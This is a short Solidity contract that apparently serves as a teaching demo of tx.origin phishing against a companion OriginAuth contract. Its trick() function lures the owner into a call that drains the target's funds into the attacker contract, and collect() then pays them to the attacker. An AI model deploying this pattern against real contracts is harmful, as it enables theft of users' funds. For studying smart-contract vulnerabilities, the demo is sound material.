// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IOriginAuth {
    function withdrawAll() external;
}

/// @title AttackOrigin — tx.origin phishing demo for OriginAuth.sol
/// @notice The owner is tricked into calling trick(). Inside trick(),
/// msg.sender is this contract but tx.origin is still the owner, so
/// OriginAuth.withdrawAll() passes its check and pays THIS contract.
/// Local test chain only; the demo simulates the owner being lured.
contract AttackOrigin {
    IOriginAuth public target;
    address public owner;

    constructor(address _target) {
        target = IOriginAuth(_target);
        owner = msg.sender;
    }

    function trick() external {
        target.withdrawAll();
    }

    // Needed to receive the drained pot via .transfer().
    receive() external payable {}

    function collect() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }
}
